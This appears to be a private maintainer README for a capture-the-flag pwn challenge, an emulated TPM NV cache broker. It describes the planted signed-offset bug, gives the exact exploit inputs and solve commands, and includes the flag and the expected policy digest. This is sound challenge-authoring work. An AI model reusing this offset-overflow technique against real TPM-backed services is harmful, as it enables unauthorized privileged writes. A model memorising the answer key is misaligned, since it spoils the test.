# Let Me In: private solution

Everything in this directory is maintainer-only review material. It never ships
in `dist/` and never enters the image build context.

```
solution/
├── README.md    this file: verify from a fresh deployment
├── WRITEUP.md   intended solution, step by step
└── solve.py     asserting end-to-end solve over the player protocol
```

`solve.py` uses `nvault.py` from this directory, which is the same menu client
the handout used to ship (deleted from the handout on the author's request).
Point `NV_PLAYER_DIR` at another copy if you keep one. TLS is added by the platform front end; pass `--ssl` when you point the
solver at a deployed instance.

## What the challenge is

One binary behind one TCP endpoint. It is a TPM 2.0 NV cache broker: it seeds a
`{handle, dirty, data[0x100]}` cache from `PUBLIC_NV` (`0x01500010`), stages
bytes into it, and commits the whole cache to `cache.nv_handle` over
`TPM2_NV_Write` using the TPM owner authorization it holds. The flag is sealed
to a persistent object at `0x81000002` behind a `PolicyNV` policy:
`POLICY_NV[0..8) == 0102030405060708`.

`POLICY_NV` (`0x01500020`) is owner-write only, so a player cannot write it. The
cache write validator adds a signed offset to an unsigned length, so
`offset = -8, length = 8` is accepted and lands on `nv_handle || dirty`. Point
the handle at `POLICY_NV`, sync, and the broker performs the privileged write
itself. `PolicyNV` then passes and the sealed object unseals.

## Build and run from clean

The image is the Konata build context `pwn/nvault/challenge`. Locally:

```bash
cd pwn/nvault
docker build -t nvault:alpha challenge
docker run -d --name nvault-alpha \
    -e FLAG='Alphactf{so_thats_why_windows_loves_tpm_so_much}' \
    -e PORT=1337 \
    -p 127.0.0.1:1337:1337 \
    --tmpfs /tmp:rw,size=64m \
    nvault:alpha
docker logs -f nvault-alpha   # wait for "starting nvault on 0.0.0.0:1337"
```

`/tmp` must be a writable mount (the deployment uses an `emptyDir`); swtpm state
and the provisioning marker live in `/tmp/nvault`. Deleting that directory, or
restarting the container, produces a fresh TPM with a new owner authorization
and a freshly sealed flag.

To reproduce the platform's TLS front end locally, wrap the port:

```bash
socat OPENSSL-LISTEN:1443,reuseaddr,fork,bind=127.0.0.1,cert=cert.pem,key=key.pem,verify=0 TCP:127.0.0.1:1337
python3 solution/solve.py --host 127.0.0.1 --port 1443 --ssl --expected 'Alphactf{so_thats_why_windows_loves_tpm_so_much}'
```

## Intended solve

```bash
python3 solution/solve.py --host 127.0.0.1 --port 1337 \
    --expected 'Alphactf{so_thats_why_windows_loves_tpm_so_much}'
```

The script asserts each stage instead of trusting the end state:

1. `POLICY_NV` reads back zeroed and `unseal` is refused.
2. A normal `write 0 8 0102030405060708` plus `sync` updates only `PUBLIC_NV`.
3. Cache contents alone never satisfy the policy.
4. `write -8 8 2000500101000000` retargets the cache to `0x01500020` and sets
   `dirty`; a second connection still sees a zeroed `POLICY_NV`, proving the
   cache is not TPM state.
5. `sync` on the exploited connection writes `POLICY_NV`.
6. `policy check` reports the sealed object's digest
   `64ed03ac54309cc063f706f9b04d36432c1adaacc6a15b05c049c74bcf59d300`.
7. `unseal` returns the flag, compared byte for byte with the deployed flag.

Manual equivalent with the handout client:

```bash
cd handout
python3 solution/nvault.py --host HOST --port PORT --ssl raw 0 8 0102030405060708 -8 8 2000500101000000
python3 solution/nvault.py --host HOST --port PORT --ssl unseal
```

## Acceptance checks run against this deployment

Container image built from `challenge/`, flag `Alphactf{so_thats_why_windows_loves_tpm_so_much}`:

| Check | Command | Result |
|---|---|---|
| Fresh provision | `docker run ...` then `docker logs` | 4 provisioning self-checks pass, listener comes up |
| Full solve | `solve.py --expected ...` | flag returned exactly |
| TLS player path | `ncat --ssl 127.0.0.1 1443` through a TLS terminator | banner prints, solve passes with `--ssl` |
| Player handout | Konata packing of `attachments.files` | one download, `pwn_let-me-in.tar.gz`: `nvault`, `src/nvault.c`, `local/` |
| Local replica from that handout | extract the archive, `docker compose -p nvault-handtest up --build -d` | provisions, solves with the handout client |
| Unauthorized NV write | `tpm2_nvwrite 0x01500020 -C 0x01500020` in the container | denied (rc 1) |
| Direct unseal | `tpm2_unseal -c 0x81000002` | denied (rc 1) |
| Restart | `docker restart nvault-alpha` | reprovisions, solve passes again |
| Exposure | `/proc/net/tcp` in the container | only `0.0.0.0:1337`; TPM 2321/2322/2323 on `127.0.0.1` |
| Published ports | `docker port nvault-alpha` | only `1337/tcp` |

## Rebuilding the handout

```bash
cd pwn/nvault
./make-handout.sh          # refreshes dist/: binary, source copy, provision.sh
```

`dist/` is the handout tree itself; every file listed under
`attachments.files` is packed by Konata into `pwn_nvault.tar.gz` with
`stripComponents: 1`, so players get one archive with `nvault`, `src/nvault.c`
and `local/` at the top level. The script exports
the broker binary from the `export-broker` stage, so the handout binary is the
deployed binary. It refuses to package the deployed flag or a 32-hex
owner-authorization-shaped value. `HANDOUT_SOURCE=0` drops `src/`.

## Reset and reprovision

- Local: `docker rm -f nvault-alpha` and start again, or delete `/tmp/nvault`
  inside the container and restart it.
- Instanced deployment: delete the instance in rCTF and create a new one. Each
  pod generates its own owner, platform, and lockout authorizations; the
  plaintext flag is shredded after sealing.
- This is a stateful challenge by design: the exploit permanently changes
  `POLICY_NV` and `PUBLIC_NV` for that instance. A team that corrupts its own
  instance needs a new one.

## Known limitations

- The TPM is emulated by an unmodified `swtpm` inside the container; there is no
  hardware TPM and no external TPM service.
- The service is one process per connection under `socat`, so state that the
  exploit depends on lives in the TPM, and the cache itself is per connection.
- The pod needs root for `swtpm` plus a writable `/tmp`, which is why this is a
  native Konata config rather than a generated starter.
- TLS terminates in front of the pod. The container itself speaks plaintext on
  `$PORT`, so local testing uses plain TCP.
